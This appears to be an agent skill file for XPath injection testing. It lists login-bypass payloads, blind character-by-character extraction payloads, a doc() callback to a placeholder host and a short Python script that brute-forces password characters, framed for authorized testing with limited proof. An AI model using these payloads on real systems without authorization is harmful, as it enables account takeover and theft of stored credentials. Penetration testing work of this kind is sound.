---
name: xpath-injection
description: "XPath injection testing. Use when user input selects nodes in an XML document or XML database, often a login or search kept in an .xml file."
metadata:
  user-invocable: "true"
---

# XPath Injection

## Shortcut
On XML-backed login/search, inject XPath metacharacters to break out of the query. Try `' or 1=1 or 'a'='a` for a login. For data, boolean-blind extract node values char-by-char with `substring()` + `string-length()`. `doc()` for callbacks exists only in XPath 2.0 and later.

## Detection
- `'` gives an error, then `x' or 'a'='a` against `x' or 'a'='b`: different answers, twice, mean your text is part of the query.
- A malformed-XPath error on `'` hints at injection (then weaponize blind, don't depend on errors).

## Payloads
Auth bypass / breakout:
```
' or 1=1 or 'a'='a           # user field: every user, mostly the first is taken
admin' or '1'='2             # user field: exactly admin, whatever the password
' or '1'='1                  # only in the LAST field (password); in the user field "and" binds first
' and count(/*)=1 and '1'='1
```
Blind extraction:
```
' and string-length(//user[1]/password)=8 and '1'='1       # length
' and substring(//user[1]/password,1,1)='a' and '1'='1      # char by char
```
XPath 1.0 has no comment sign: always end inside an open quote, `... or 'a'='a`.

Only XPath 2.0 and later (Saxon, BaseX, eXist). PHP, Python's lxml, .NET and the JDK have 1.0 and answer "unknown function":
```
' and doc('http://YOURS/x') and '1'='1
' and substring(//user[1]/name,1,1)=codepoints-to-string(97) and '1'='1
```

## Bypasses
- Quotes filtered -> compare two nodes, or use numbers: `string-length(...)=8`; `codepoints-to-string()` in 2.0.
- `name()`/`count()`/`position()` to enumerate structure when you can't guess node names.

## Escalation & Impact
- Auth bypass -> admin login. Blind extraction -> dump the whole XML store (credentials, PII) char-by-char -> ATO.

## Blind script
```python
import requests, string
flag=""
while True:
  for c in string.printable:
    if c in "'": continue
    r=requests.get("http://t/",params={"x":f"admin' and substring(//user[1]/password,{len(flag)+1},1)='{c}"})
    if "TRUE" in r.text: flag+=c; print(flag); break
  else: break
```

## Proof
- Logged in as your test account without its password, or one field of it read letter by letter. Don't dump the file.

## Do not report
- An error after `'` and nothing more, or "invalid" for every odd character.

## Tools
- [xcat](https://github.com/orf/xcat) (automated XPath extraction), Burp Intruder.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XPATH%20Injection
- https://owasp.org/www-community/attacks/XPATH_Injection
